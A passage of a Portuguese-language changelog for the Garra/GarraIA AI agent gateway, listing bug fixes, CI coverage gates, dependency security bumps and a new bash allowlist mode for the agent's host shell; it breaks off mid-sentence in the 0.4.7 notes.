- **Telegram: falha de rede no GetMe deixa de ser reportada como token inválido, e ganha retry (#1594).** O `connect()` fazia um único `get_me()` e tratava QUALQUER erro como "Telegram token inválido" — sob Termux/Android uma falha de SSL/DNS (Bionic sem `SSL_CERT_FILE`) mandava o operador trocar um token que estava certo, e o canal nem subia.

Agora o erro é classificado: `Unauthorized`/`Not Found` (a API respondeu) continua "token inválido" e falha de primeira; rede/IO é transitória e re-tenta com backoff exponencial (3 tentativas) antes de falhar — e a mensagem final diz que NÃO é o token e aponta o diagnóstico de rede (Termux: `SSL_CERT_FILE`, bloco Termux do `garraia doctor`). Cada tentativa loga classe, contagem e o erro cru para o diagnóstico em ambiente restrito. A política de retry é genérica e testada sem rede: transitório recupera, token inválido não gasta retry, esgotado devolve a contagem certa.

Refs #1594
- **`garra update` e `garra rollback` deixam de sair com exit 0 na falha (#1603).** Os ramos de erro imprimiam a mensagem no stdout e o processo devolvia sucesso, escondendo a falha de scripts e automacao. A mensagem agora vai para stderr com a cadeia de erro completa e o processo sai com 70 (sysexits `EX_SOFTWARE`), no padrao ja usado por `config check`, `doctor` e `desktop`.
- fix(cli/gateway): `.env` e lido apenas do diretorio atual, sem walk-up pelos pais — `dotenvy::dotenv()` e `dotenvy::from_filename(".env")` sobem os diretorios pais ate achar um `.env`, e um arquivo na raiz do repo injetava `GARRAIA_CONFIG_DIR`, `GARRAIA_EXECUTION_PROFILE` e credenciais em todo comando `garra` e em todo boot do gateway rodado de dentro de uma subpasta; CLI e gateway agora usam `dotenvy::from_path(".env")`, que e `File::open` puro: o `.env` do proprio diretorio continua valendo, o do pai deixa de valer (#1604)
- docs(channels): `channels.md` para de dizer que `whatsapp_linked` nao existe no `config.yml` — o canal de dispositivo vinculado tem canal proprio na `garraia-channels`, validacao no `config check` e entrada documentada (`type: whatsapp_linked`) no `whatsapp.md` com a Access Policy v2 do ADR 0025; o texto antigo apontava para uma ausencia que ja nao existe (#1605)
- **1611 — Workers de uploads e de recorrencia libertam o advisory lock na MESMA sessao que o pegou.** Os dois workers adquiriam `pg_try_advisory_lock` numa conexao do pool e tentavam liberta-lo noutra, via `tokio::spawn` dentro do `Drop` de um guard. Advisory lock no Postgres e **por sessao**: `pg_advisory_unlock` chamado noutra conexao devolve `false` e nao faz nada. Como o sqlx devolve a conexao ao pool sem resetar a sessao (sem `DISCARD ALL`, e o `ping()` do `test_before_acquire` e so um `write_sync`), o lock sobrevivia a todo tick seguinte. Efeito real: a partir do primeiro tick as demais replicas ficam **permanentemente** bloqueadas de varrer, e na vencedora a varredura degrada — o lock e reentrante por sessao, entao um tick posterior que cair na MESMA sessao do pool segue funcionando. Perda silenciosa: nenhum dado, nenhuma violacao de RLS, so a janela contratada de expiracao/recorrencia que deixa de ser cumprida.

- O padrao correto ja existia em `account_purge_worker.rs` (escrito no #1610): adquire UMA `PoolConnection`, fixa ela do acquire ao unlock, e se o unlock devolver `false` fecha a conexao para que o Postgres solte o lock junto com o backend. Os dois workers passam a seguir esse mesmo padrao, com o trabalho extraido para `locked_tick(conn, ...)` sobre a conexao ja fixada — assim, se a sessao morrer no meio do lote, o lock cai junto e a retomada e feita pelo proximo tick que conseguir o lock.

- `uploads_worker.rs` e `tasks_recurrence_worker.rs` sao duas copias do mesmo defeito; corrigir so uma seria tratar sintoma. Literais `LOCK_SQL`/`UNLOCK_SQL` como `const` (o sqlx 0.9 so aceita `&'static str`, e manter lock e unlock no mesmo literal impede que os dois divergam).

- **Defeito independente achado pelo teste de regressao:** `tasks_recurrence_worker` vinculava `batch_size: i64` (`bigint`) contra `due_task_recurrences(timestamptz, int)` (migracao 033). O Postgres nao faz cast implicito de `bigint` na resolucao de funcao, entao **toda varredura morria antes de varrer** com "function due_task_recurrences(timestamp with time zone, bigint) does not exist". Corrigido com `.bind(batch_size as i32)`, o mesmo cast que `uploads_worker` ja fazia.

- `tests/rest_v1_task_recurrence_worker.rs` (novo) e `tests/rest_v1_uploads_delete_worker.rs` (estendido) contam os holders do lock via `pg_locks` e falham se ele nao voltar a zero. Ambos incluem um **auto-teste do detector**: eles primeiro provam que DETECTAM um lock segurado, para que uma refactor futura nao consiga deixar a query devolvendo sempre 0 e deixar as assercoes verdes sem provar nada. Ambos foram verificados contra o codigo antigo: falham com `left: 1, right: 0`.

Refs #1611
- **Ledger: o `line` das 4 entradas pré-existentes #40, #41, #42 e #115 volta ao span do alerta vivo (738/749/870/2201).** O PR #1619 tinha comitado a linha derivada pelo `check-ledger-anchors.py` a partir do código atual (739/750/871/2205), mas o `codeql-reapply-dismissals.sh --apply` valida o `line` contra o span do alerta registrado no GitHub — e enquanto o CodeQL não reanalisar a main, esses números divergem e o `--apply` aborta fail-closed (exit 2), bloqueando o dismiss dos #181–#188 junto. Contrato dos dois ferramentas: *anchors* deriva do código, *reapply* exige o alerta vivo; o estado correto de uma entrada cujo alerta ainda não foi reanalisado é o span do alerta. O reancoragem automático só entra depois da re-análise (ou via `codeql-rekey-ledger.py`, que é feito pra isso).

Refs #1618
- O loader valida `GARRAIA_CONFIG_DIR` na ingestão: valor placeholder de `.env.example` (ex.: `/custom/config/path` vindo do `.env` do CWD) ou vazio agora cai no config_dir padrão com aviso, em vez de derrubar qualquer comando com `EACCES (os error 13)` opaco — inclusive o `garra config check` (#1620).
- **Schema de `garra_agent` anuncia o teto do operador (#1626).** `timeout_secs`
  passa a sair com `maximum` e `default` derivados de `agent_max_seconds`, em vez
  de 600/300 fixos; antes o schema dizia que um valor valia e a recusa vinha depois.
- **Dois testes que falhavam por corrida entre testes paralelos deixam de piscar no CI (#1633).** `uninstall_smoke` copiava o binario para um tempdir e o `spawn` recebia `ETXTBSY` quando outro teste do mesmo processo ainda tinha o descritor de escrita da propria copia aberto entre `fork` e `exec` — agora o `spawn` tenta de novo nesse erro e so nele. `hub_inacessivel_registry_fica_vazio` obtinha uma porta "sem nada escutando" com bind + drop, e os hubs falsos dos testes vizinhos podiam herdar a mesma porta efemera no intervalo; o listener agora fica vivo e recusa cada conexao aceita.

### Security
- security(release): cada asset da release ganha attestacao de proveniencia verificavel com `gh attestation verify` (#1606)
- bump music-metadata de 11.15.0 para 11.16.1 na ponte WhatsApp, fechando os alertas Dependabot #47 (exaustao de memoria no parser EBML) e #48 (loop infinito sincrono em MP4 stsd com sample-entry size 0); dependencia transitiva de @whiskeysockets/baileys, dentro da faixa ^11.12.3 — so o lockfile mudou
- **Ledger do CodeQL recebe os 8 alertas `rust/path-injection` (high) de `uploads.rs` e `session_workspace.rs` (#181–#188).** Auditoria por entrada concluiu falso-positivo nas duas causas-raiz: o caminho do staging nasce de `Path<Uuid>` tipado (extractor do axum rejeita não-UUID com 400 antes do handler) e o workspace de sessão nasce do digest SHA-256 hex de 32 chars do `session_id` — nenhum dos dois charset expressa traversal, e o CodeQL Rust pack não modela as duas transformações como sanitizer. As 8 entradas entram no `.json` e no `.md` com justificativa, disambiguators nos snippets ambíguos (#186/#187) e regressão nova `o_nome_do_subdiretorio_e_sempre_hex_de_32_nunca_escapa_charset`, que assera len/charset para ids adversariais. O checker derivou linhas novas para 4 entradas pré-existentes (#40, #41, #42, #115), mas o `line` de uma entrada espelha o span do **alerta vivo** (é o que o `--apply` valida) — enquanto o CodeQL não reanalisar, código e alerta divergem e o valor derivado derruba o `--apply` fail-closed; as 4 linhas seguem o alerta, e o reancoragem automático só entra após re-análise ou via `codeql-rekey-ledger.py` (corrigido no PR seguinte). Dismissals aplicados via `codeql-reapply-dismissals.sh --apply` após o merge.

Refs #1618
- **Vinte e quatro advisories RUSTSEC fechados de uma vez (seis do `quinn-proto`, quatro do `rustls`, treze da arvore `wasmtime`/`wasmtime-wasi`, um do `unsafe-libyaml`), e o `cargo-deny` volta a passar sem nenhuma excecao nova (#1630).** `rustls` 0.23.45 -> 0.23.46 (RUSTSEC-2026-0346 a -0349: `Debug` de sessao vazando segredo TLS, dado bufferizado apos rejeicao de ECH, descompressao brotli de certificado ate 1 GiB antes da autenticacao e downgrade de key exchange por `ServerHello` nao autenticado); `quinn-proto` 0.11.16 -> 0.11.18 (RUSTSEC-2026-0338 a -0343: panics e exaustao de memoria acionaveis pelo peer remoto); `wasmtime`/`wasmtime-wasi` 49.0.2 -> 49.0.3 (RUSTSEC-2026-0352 no `wasmtime-wasi`, escape do sandbox de filesystem ao renomear symlink com barra final, e RUSTSEC-2026-0353 a -0364 no `wasmtime`: panics do host no component model, limites de handle table e tags desalinhadas — sem subir o MSRV, que segue 1.96); `chacha20` 0.10.0 (yanked) -> 0.10.2. O `serde_yaml` 0.9.34, que arrasta o `unsafe-libyaml` arquivado (RUSTSEC-2024-0449, sem versao corrigida), e trocado pelo fork mantido `serde_norway` 0.9.42 — mesma API, mesmo comportamento, `unsafe-libyaml-norway` por baixo — em `garraia`, `garraia-config`, `garraia-gateway`, `garraia-learning` e `garraia-skills`. Nenhuma entrada foi adicionada ao `ignore` do `deny.toml` nem do `audit.toml`.

## [0.4.8] - 2026-10-07

**Seguranca no topo desta release.** Quem esta na 0.4.7 executa bash no host **sem** fronteira de allowlist: a 0.4.8 estreia o modo `HostComAllowlist` (#1272), em que `agent.bash_allowlist` deixa de ser dispensa de confirmacao e vira limite real — todo comando fora dela e negado antes do tier arriscado, com a denylist do `safety_gate` sempre na frente. O `wasmtime` que alimenta esse sandbox sobe de 48.0.2 para 49.0.2 em dois passos (#1524, #1559), fechando **onze advisories** — quatro no salto para 49.0.1 e sete no patch para 49.0.2, este sem elevar o MSRV. A secao Seguranca abaixo detalha advisory por advisory.

Alem da fronteira de bash, esta release consolida a coleta de cobertura que o quality ratchet sempre perdia (#1566), religa os seis canais que o README ja anunciava (#1567), corrige o escape de aspas na allowlist do bash (#1579) e traz o restante das correcoes listadas abaixo.

### Adicionado

- **Bash roda no host restrito a `agent.bash_allowlist` (#1272).** Nova exposicao `HostComAllowlist`: quando a config declara padroes de comando (prefixo* no fim ou comando exato), o `BashTool` entra em modo allowlist-only — a allowlist deixa de ser dispensa de confirmacao e vira FRONTEIRA, todo comando fora dela e negado antes do tier arriscado, com a denylist do `safety_gate` sempre na frente.
- **`docs/voice.md` ganha a secao "Known pitfalls with the stock app" (#1539).**
  Duas armadilhas de quem sobe o `multilingual_app.py` do Chatterbox pela
  primeira vez: a sonda de saude que batia na rota errada (bug do gateway,
  corrigido na #1538 — a secao diz para atualizar, e so descreve o workaround
  para quem esta preso em 0.4.7 ou anterior) e os prompts de voz default, que
  sao URLs `https://` passadas cruas ao `librosa.load` e quebram a sintese sem
  voz enviada. O passo de troubleshooting "TTS not responding" para de mandar
  consultar `/health`, rota que o Gradio nao serve.
- **Tool `telegram_send_voice`: a Garra fala por iniciativa propria (#1557).**
  Sintetiza o texto (ate 1000 caracteres) com o TTS configurado e entrega como
  voice message no Telegram. O destino e a mesma decisao do `telegram_send`
  (chat da sessao, ou `chat_id` explicito so se estiver em
  `proactive_chat_ids`), compartilhada em `resolver_alvo_telegram`. Mapeada para
  `MessageSend` na tabela de capacidades, com teto proprio de 2 vozes por minuto
  por sessao. Falha de TTS vira erro explicito, sem fallback silencioso para
  texto; a tool some da lista quando falta TTS ou o canal esta offline. O
  adaptador Telegram aceita `MessageContent::Audio` apenas com caminho local.
- **Web Console: pagina global Agents & Permissions (#1433).** Generaliza a pagina WhatsApp Access para um lugar so: principais e suas capacidades efetivas por canal, pelo mesmo motor de politica (ADR 0025) e pelo vocabulario do registro de capacidades (#1385), sem logica de autorizacao duplicada. Nova rota de leitura `GET /admin/api/permissions/overview` (guarda `Channels/Read`) devolve o perfil de execucao, a legenda das classes (cada uma marcada sensivel ou nao), e cada canal suportado com a sua fonte de politica — hoje so o `whatsapp_linked` tem motor por principal, os demais sao listados com honestidade (`policy: not supported yet / defaults`). Para o `whatsapp_linked`, a matriz por principal traz as classes efetivas (teto do principal interseccao registro) com as sensiveis destacadas; identidades so por `...1234`. A pagina nao edita: leva ao caminho unico da pagina WhatsApp Access. Elevacao sensivel (conceder a um principal uma classe mutante que ele nao tinha) passa a exigir confirmacao explicita ENFORCADA no servidor: `POST /admin/api/whatsapp/access` recusa com 409 `elevation_confirmation_required` sem `confirm_elevation: true`. Responsivo (360px, matriz rola no proprio container) e acessivel (ARIA em regioes, tabela e avisos).
- **Exportar e importar a politica de acesso do WhatsApp, sem segredo (#1435).**
  `garraia whatsapp access export [--out <arquivo>] [--redact-pii]` e
  `GET /admin/api/whatsapp/access/export` produzem um documento versionado
  `garraia.access-policy` (v1) montado campo a campo por allowlist da politica
  (admissao, default, niveis, grupos, bloqueios): nunca serializando a secao,
  entao token, cofre e material de sessao ficam de fora por construcao.
  `--redact-pii` mascara as identidades para os quatro ultimos digitos e marca
  o export como nao-importavel; na API o export e redigido por padrao e o
  export cru (`?redact_pii=false`) exige `Channels/Update` e e auditado.
  `garraia whatsapp access import <arquivo>
  [--confirm-widening] [--dry-run]` e `POST /admin/api/whatsapp/access/import`
  validam formato e versao (formato desconhecido e versao de major futuro sao
  recusados), recusam export redigido, substituem a politica inteira (limpando
  o legado e preservando `enabled`/`default_mode`/sessao), mostram o impacto
  por principal pelo mesmo motor do `--dry-run` e exigem confirmacao explicita
  para qualquer alargamento. A escrita e atomica com backup
  `config.yml.import-bak` (0600, sem seguir symlink) para rollback, e o import vai para o audit como a
  acao `import`.

### Alterado

- **`garraia doctor` mostra o shell do agente no Termux (#1560).** O bloco Termux ganhou o item `Tool bash`, decidido pela mesma funcao do gateway e do `mcp-server`: sem docker/podman (sempre o caso no Android) e sem `agent.bash_allowlist`, o item aparece como aviso com a receita do modo allowlist-only no host (#1272), em vez de o operador so descobrir pelo proprio agente. A descricao do modo `HostComAllowlist` em `doctor`, `/api/diagnostics` e `garra_status` agora diz explicitamente "SEM sandbox". `docs/installation.md` documenta o shell no Termux.

### Corrigido

- **`.quality/baseline.json` deixa de dizer `coverage_pct: null` (#1566).** O
  #1573 consertou a corrida que impedia o ratchet de achar o `lcov.info` e
  fixou os numeros num doc versionado, mas o baseline estruturado — o arquivo
  que o `compare.py` de fato le — continuava em
  `{"coverage_pct": null, "status": "not_collected_yet"}`, congelado em
  2026-09-22 (`af3227c`). Agora traz 72,00% de linha (110.863 / 153.982, 451
  arquivos), medidos pelo job `Coverage (cargo-llvm-cov)` do run 37538157886
  em `main` no commit `13e6f1dc`, e gravados pelo `freeze-baseline.py` a
  partir do `lcov.info` daquele run — nao a mao, o invariante anti-fraude
  continua valendo. No mesmo passo o ratchet estrito **aperta** o
  `max_file_lines` de 10.513 para 6.933, o valor real, e corrige o
  `max_file_path` para `crates/garraia-config/src/check.rs`: o antigo apontava
  para `garraia-agents/src/runtime.rs`, que ja nao e o maior arquivo do repo.
  Os contadores `files_over_{700,1500,2500}` ficam nos valores mais apertados
  (112 / 40 / 16) em vez de serem relaxados para a medicao de hoje
  (123 / 45 / 18) — o relatorio passa a registrar essas tres como regressao
  real, o que elas sao. O AI Quality Ratchet segue `report-only`: nenhuma PR
  e bloqueada por ele.
- **Piso de cobertura que derruba o build (#1566, criterio 2).** O job
  `Coverage (cargo-llvm-cov)` media, publicava o comentario de PR e seguia —
  observabilidade, nao controle. Agora o `scripts/ci/coverage_gate.py` reprova
  o job abaixo de `COVERAGE_FLOOR_PCT`, hoje `70.0`. Proveniencia do numero:
  70% de cobertura **agregada** do workspace e uma decisao nova do
  maintainer (2026-10-07), guardrail adicional — **nao** e uma exigencia
  literal do ROADMAP, cuja meta ">= 70%" vale para crates de dominio
  (garraia-agents, garraia-db, garraia-security, garraia-workspace). A
  medicao de 72,00% deixa ~2 pp de folga. O gate le o
  `lcov.info` pelo **mesmo** `parse-llvm-cov.py` que escreve o baseline, para
  que os dois numeros nao possam divergir por existirem dois parsers; compara
  com `>=`, inclusivo; e e **fail-closed** — `lcov.info` ausente ou
  vazio reprova, porque um run nao medido nao e um run aprovado. Fica como
  **ultimo** step do job, depois dos artifacts e do comentario, para que a
  reprovacao nunca esconda a informacao de quem vai consertar. Nao e o AI
  Quality Ratchet e nao antecipa o PR-4 do plan 0064: sao controles
  independentes.

- **`.mcp.json` da raiz volta a subir o servidor MCP (#1536).** A entrada
  apontava para `./target/release/garra`, um caminho relativo a um binario que
  so existe depois de `cargo build --release` e so resolve se o cliente MCP
  abrir exatamente na raiz do repo — em worktree limpo o servidor nunca subia.
  Agora usa `garra` do `PATH`, como o `mcp.json.example` sempre usou. No mesmo
  arquivo faltava `GARRAIA_MCP_ENABLE_TOOLS=1`, sem o qual `tools/list`
  anuncia apenas `garra_ask` e `garra_agent` nunca chega ao host.
- **Chatterbox saudavel deixa de ser reportado como fora do ar (#1538).** A
  sonda de fallback batia em `/gradio_api/config`, rota que nenhuma versao do
  Gradio serve (4.x a 6.x servem o config em `/config`): com a raiz
  indisponivel o gateway dizia `❌ tts-chatterbox` e mantinha o modo voz
  desligado contra um `multilingual_app.py` de pe. A cadeia agora e `/` →
  `/config` → `/gradio_api/info`, para na primeira 2xx, e e a MESMA nos dois
  lugares que sondavam separado (`ChatterboxClient::health_check` e o check
  `tts-chatterbox` do `/api/health`), que antes podiam discordar. O WARN da
  falha nomeia cada rota e o que ela respondeu, entao "nada escutando"
  (`connect failed`) e "de pe na rota errada" (`HTTP 404`) deixam de sair com a
  mesma linha sem status. `docs/voice.md` troca o `curl /health` do
  troubleshooting — rota que o app stock nao serve — pelas tres rotas reais.
- **Dois perfis `llm:` do mesmo tipo param de disputar um slot de provider (#1540).**
  Os arms `openai` e `ollama` do bootstrap registravam todo perfil com o id do
  **tipo**, entao duas entradas `provider: openai` (um llama-server local e um
  Ollama OpenAI-compat, p. ex.) colidiam em `"openai"`: `get_provider` so
  achava a primeira e a ordem de registro vinha da iteracao do `HashMap` de
  config — o provider efetivo, e o default, eram sorteados a cada boot. Em
  0.4.6 a mesma config alternava o `/api/health.model` entre dois modelos, e no
  boot em que o Ollama ganhava toda conversa com tools quebrava. Agora cada
  perfil e registrado pela **chave** (`with_name`), como os arms de nuvem ja
  faziam, e `agent.default_provider` / `fallback_providers` / `model=<chave>/...`
  passam a enderecar a instancia certa. Perfil cuja chave e o proprio tipo
  (`openrouter`) nao muda; um `agent.default_provider` que nomeia o *tipo* sem
  existir como chave no mapa `llm:` agora cai num WARN explicito em vez de
  resolver para um perfil aleatorio.
- **O fallback de provider usa o modelo DELE, e o SSE para de engolir o erro do
  provider (#1541, defeitos 3 e 4).** (3) O laco de fallback repassava o
  `LlmRequest` do primario intacto, `model` incluso — e `model` e o nome que
  *aquele* backend entende. Um llama-server local servindo `glm53-flash` caia, o
  openrouter recebia `glm53-flash` e respondia 400 `is not a valid model ID`; o
  usuario via `all providers failed`, como se o fallback nem existisse. Agora o
  `model` so sobrevive quando nomeia o proprio fallback (`openrouter/auto` indo
  para o openrouter); nos demais casos vira string vazia, que desde sempre
  significa "provider, use o seu modelo configurado" em todos os adaptadores —
  ou seja, o fallback passa a usar o `llm.<perfil>.model` que a config ja dizia.
  Vale nos dois lacos, batch e streaming. (4) Em `stream: true` o `Err` do turno
  era descartado por um `if let Ok(..)`: o canal de deltas fechava sem nenhum
  delta e o SSE terminava em `finish_reason: "stop"` mais `[DONE]` — uma
  resposta em branco com cara de sucesso, indistinguivel de um modelo que
  escolheu nao falar. O turno agora reporta o desfecho por um canal proprio e o
  stream emite `{"error": {...}}` (convencao que vLLM/llama.cpp/LiteLLM ja usam)
  em vez de mentir `stop`.
- **Modelo HuggingFace servido pelo Ollama para de ser mandado ao openrouter
  (#1541, defeito 2 — o que sobrou depois da #1540).** Prefixo nao registrado
  com barra ia para o openrouter, porque ele de fato proxia `minimax/...`,
  `yi/...` e outros fora da tabela de tipos. Mas
  `hf.co/unsloth/Qwen3.8-27B-GGUF:UD-Q8_K_XL` tem duas barras, e id do
  openrouter e sempre `vendor/modelo` — mandar assim era 400 garantido. Agora
  so uma barra qualifica para a tentativa via openrouter; o resto cai no
  provider default. Nenhum id real do openrouter sai do caminho.
- **`POST /v1/chat/completions` sem `model` deixa de mandar `"gpt-4"` ao backend (#1541).**
  O handler fazia `body.model.unwrap_or_else(|| "gpt-4")` e entregava isso ao
  runtime como se o cliente tivesse pedido, entao um llama-server ou Ollama
  local respondia 404 `model 'gpt-4' not found` — a API OpenAI-compat era
  inutilizavel justamente para o cliente que omite `model` porque quer o
  default do servidor. Agora o corpo sem `model` chega ao provider como o
  sentinel vazio que ele ja sabe resolver com o proprio `configured_model`
  (mesma decisao que o A2A tomou), e o campo `model` do response/SSE ecoa o
  modelo que de fato atendeu. Os outros tres defeitos da #1541 (prefixo de
  chave de perfil, model do fallback e erro engolido no SSE) seguem abertos.
- **`restart` para de criar daemon orfao quando o gateway roda sob systemd (#1542).**
  `garraia restart` matava o daemon da unit e subia um processo novo por fora
  dela: o orfao ficava com a porta e a unit entrava em crash-loop contra
  `Address already in use` — 4606 reinicios em ~8h numa instalacao 0.4.6, com o
  log parecendo um MCP reconectando sem parar. A CLI agora le o cgroup de quem
  esta na porta e, se for uma unit systemd, recusa **antes** de parar qualquer
  coisa (exit 78), nomeando a unit e o `systemctl [--user] restart` certo.
  Recusa em vez de delegar porque a unit sobe pelo `ExecStart` dela e as flags
  da invocacao (`--host`/`--port`/`--with-voice`) sumiriam em silencio.
  Escotilha: `GARRAIA_ALLOW_SYSTEMD_RESTART=1`.
- **Remediation do MCP deixa de mandar rodar um subcomando que nao existe (#1543).**
  O registro de capacidades e o check `tools.capabilities` do `/api/diagnostics`
  diziam `garraia mcp restart <nome>`, mas `garra mcp` so tem `list`, `inspect`,
  `resources` e `prompts` — o operador tentava o comando, tomava erro de clap e
  perdia tempo justamente no momento em que um servidor MCP estava fora do ar.
  Os textos agora apontam para o caminho real, `POST /admin/api/mcp/<nome>/restart`
  (o mesmo do botao Restart na aba MCP Servers do console), e um teste varre o
  fonte do gateway para o comando fantasma nao voltar. O texto agora tambem
  distingue `retrying` (o supervisor reconecta sozinho) de `failed` (os
  `max_restarts` acabaram e so o restart manual traz de volta), para ninguem
  reiniciar a mao um servidor que ja ia voltar.
- **`bind_fail_closed_cli` deixa de flakear por porta compartilhada (#1544).**
  `porta_livre()` pedia uma porta efemera ao kernel e a liberava na hora; o
  kernel reusa porta liberada, entao dois dos seis testes que rodam em paralelo
  podiam receber a mesma. Um deles sobe o gateway de verdade e o deixa vivo por
  3s, e era esse listener que o outro encontrava ao provar que a recusa nao
  escutou — `Address already in use` sem nada errado no binario. As portas
  entregues agora ficam num registro process-wide. So alvo de teste.
- **Perfis `llamacpp` e `anthropic` voltam a resolver por chave, e o fallback por
  tipo volta a funcionar (#1554).** O #1540 deu id por perfil aos arms `openai` e
  `ollama` do bootstrap e deixou `anthropic` e `llamacpp` para tras. O `llamacpp`
  tinha um agravante proprio: o id que ele registra (`llama-cpp`, com hifen)
  **nao** e igual ao `provider:` que o config usa para escolher o arm
  (`llamacpp`), entao um perfil unico ja bastava para quebrar — nao resolvia nem
  pela chave nem pelo fallback por tipo, e `agent.default_provider` apontando
  para ele era silenciosamente ignorado (so um WARN no log) enquanto o gateway
  seguia atendendo por outro provider, com a config aparentemente correta. Com
  dois perfis do mesmo tipo, os dois arms repetiam a colisao de slot do #1540.
  Agora `AnthropicProvider` e `LlamaCppProvider` tem `with_name` e os dois arms
  registram pela chave do perfil, e `resolve_registered_provider_id` conhece a
  traducao tipo -> id canonico a partir de uma constante publica, em vez de um
  literal repetido.
- **`agent.default_provider` que nomeia o *tipo* volta a resolver quando ha um
  unico perfil daquele tipo (#1554).** Isto e uma mudanca de comportamento em
  relacao ao #1540, que transformou esse caso num WARN: ao registrar todo perfil
  pela chave, o #1540 quebrou sem perceber quem tinha `default_provider: ollama`
  com `llm.local.provider: ollama`, porque o registro passou a ser `local`. A
  correcao do #1554 teria repetido o estrago com `anthropic` e `llama-cpp`.
  Agora o nome pedido e procurado em tres lugares: id registrado, chave de
  perfil e — novo — tipo cujo perfil foi registrado pela chave. O terceiro passo
  exige **exatamente um** candidato: com dois perfis do mesmo tipo o nome e
  genuinamente ambiguo e a recusa com WARN continua, porque escolher um seria
  reintroduzir o sorteio por boot que o #1540 existiu para matar.
- **`bash`: aspas agora protegem a prosa do argumento na allowlist (#1579).**
  A varredura `META_SHELL` olhava a string crua e tratava parenteses, `;`,
  `|`, `$` etc. **dentro de aspas** como "comando composto" — um `forja-ask`
  com "(transcreva o conteudo completo)" na mensagem era negado mesmo com o
  prefixo `forja-ask *` liberado pelo operador. Agora a checagem segue a
  tokenizacao do shell: aspas simples literalizam tudo; aspas duplas mantem
  ativos so crase, escape e `$` que abre expansao (o `$` de `"R$ 50"` e
  literal); aspas nao fechadas continuam negando. Composto real (`;`, `&&`,
  pipe, `$(...)`, redirecao, newline) segue nunca casando. Fecha a lacuna de
  usabilidade do modo allowlist-only que esta release estreia (#1272).
- **A cobertura que o quality ratchet sempre perdia, e o baseline versionado
  (#1566).** `quality-report.md` trazia `coverage_pct: None` em todo run, e a
  causa nao era falta de instrumentacao: o job `ratchet` (timeout 10 min, ~3
  min de trabalho) sempre olha antes do job `coverage` do `ci.yml` (timeout 45
  min, 21-30 min de execucao) terminar, e o filtro `conclusion == "success"`
  descartava o run ainda em andamento. A busca passa a varrer os ultimos 20
  runs por um `completed`+`success` e, quando o SHA da PR ainda nao fechou, cai
  para o ultimo run verde de `main`, gravando a procedencia do `lcov.info` no
  step summary (com `NOT this PR` explicito no fallback). Continua
  best-effort: nenhuma falha ali derruba o job. Novo baseline versionado em
  `docs/coverage-baseline-2026-10.md` fixa os numeros reais — 71,99% de linha
  no agregado, por crate, com a politica de exclusao aceita e a meta do
  ROADMAP reavaliada.
- **A tabela de canais volta a dizer o que o build default liga (#1567).**
  README, README.pt-BR e ROADMAP §4.4 diziam que Google Chat, Microsoft Teams,
  Matrix, LINE, IRC e Signal estavam "implementados no crate, wiring no
  gateway pendente", e o badge anunciava "5 channels". Os seis estao ligados no
  build default desde antes disso: `garraia-gateway` liga as features de canal
  incondicionalmente e o `server.rs` instancia os seis no boot, sem `cfg` —
  Google Chat, Teams e LINE por rota de webhook, Matrix, IRC e Signal por
  conexao no boot com retry em backoff. Badge passa a 11, a tabela de status
  distingue 🔹 (ligado, cobertura unitaria no crate) de ✅ (ligado e coberto por
  teste de integracao do gateway), e a §4.4 do ROADMAP fica fechada com a
  pendencia real nomeada: falta teste de integracao do gateway para os seis.

### Segurança

- **wasmtime 48.0.2 → 49.0.1 fecha quatro advisories, e o piso de MSRV sobe para
  1.96 (#1524).** O 49.0.1 corrige `GHSA-m63x-6p34-q65x` e
  `GHSA-jqpg-j7w6-42pr` (combustivel gasto por callees de `call_ref` e por
  lifting de record dinamico deixava de ser contabilizado), `GHSA-c9gc-w9vx-w86p`
  (exaustao de memoria do host na escrita de corpo HTTP de saida) e
  `GHSA-j2g9-4prp-pf6h` (panico com datetime fora de faixa no
  `set-times`/`set-times-at` do filesystem WASI). Sem migracao de API no
  `garraia-plugins/src/runtime.rs` desta vez. A arvore do cranelift 0.136.1
  declara `rustc 1.96.0`, entao o `rust-version` do workspace e o job
  `MSRV check` acompanham — quinto bump com essa forma, e o piso real continua
  ditado pela arvore do wasmtime, nao pelas demais deps.
- **wasmtime 49.0.1 -> 49.0.2 fecha sete advisories, e o piso de MSRV NAO sobe
  (#1559).** Tres no `wasmtime` — `RUSTSEC-2026-0325` e `RUSTSEC-2026-0326`
  (corrupcao da heap do GC: import de tag WebAssembly com tipo errado, e
  rooting ausente para valores do GC vivos atraves de `try_call`) e
  `RUSTSEC-2026-0327` (contagem de resultados do callback async-lifted de
  componente sem validacao, com estouro de buffer na pilha nativa) — e quatro
  no `wasmtime-wasi`: `RUSTSEC-2026-0321` (o `poll_oneoff` do WASI preview 0
  burlava a contabilidade de combustivel), `RUSTSEC-2026-0322` (memoria do host
  alocada em excesso quando o guest nao tem stdio), `RUSTSEC-2026-0323`
  (`fd_readdir` copiava padding de struct nao inicializado para a memoria do
  guest) e `RUSTSEC-2026-0324` (guest derrubava o host com timestamp de
  filesystem anterior a epoch no wasip3). O `Security - cargo audit` agendado
  ficou vermelho em 2026-10-03 com os sete.
  Patch de lockfile apenas: o `Cargo.toml` ja pedia `wasmtime = "49"`, entao
  nao houve mudanca de manifesto nem migracao de API no
  `garraia-plugins/src/runtime.rs`. E o primeiro bump de `wasmtime` em seis que
  **nao** eleva o `rust-version` — a arvore do 49.0.2 (cranelift 0.136.2,
  pulley/wiggle 49.0.2) segue declarando `rustc 1.96.0`, igual a do 49.0.1,
  entao o job `MSRV check (1.96)` e o piso do workspace ficam como estao.


## [0.4.7] - 2026-09-28

Release de correção curta, cortada para levar aos usuários um bug observado em
produção na v0.4.6: um lote paralelo de ferramentas furava o orçamento de
execução e derrubava o turno **depois** de tudo já ter rodado (#1523). O
orçamento só era conferido antes de cada chamada ao modelo, então uma resposta
com 15 ferramentas rodava inteira contra um teto de 10; no modo `search` — o
piso do WhatsApp pessoal — o turno morria em `execution budget exceeded` sem o
modelo ver um único resultado, e o canal respondia "Tente de novo em instantes"
para um pedido que falharia de novo. Agora o orçamento é conferido **por
chamada**: a que passaria do teto não executa e volta ao modelo dizendo por quê,
e com o orçamento esgotado o modelo ganha uma volta final, avisada, para
responder com o que já coletou.

Junto sai o que já estava verde na `main` desde a v0.4.6: os **presets nomeados
de permissão** (#1434), que fecham mais uma peça da Access Policy v2 dando nome
canônico (`chat_only`, `read`, `developer`, `full_pod`) a combinações de
`level`/`write` pelo mesmo caminho único de mutação — apelido calculado ao vivo,
não campo novo guardado no `config.yml` —, e a atualização das famílias
`utoipa` (#1526) e `opentelemetry` (#1527) em bloco, com grupos novos no
Dependabot para que facades acoplados parem de subir pela metade.

A v0.4.6 publicada **não foi tocada**: sua tag, sua Release e seus 55 assets
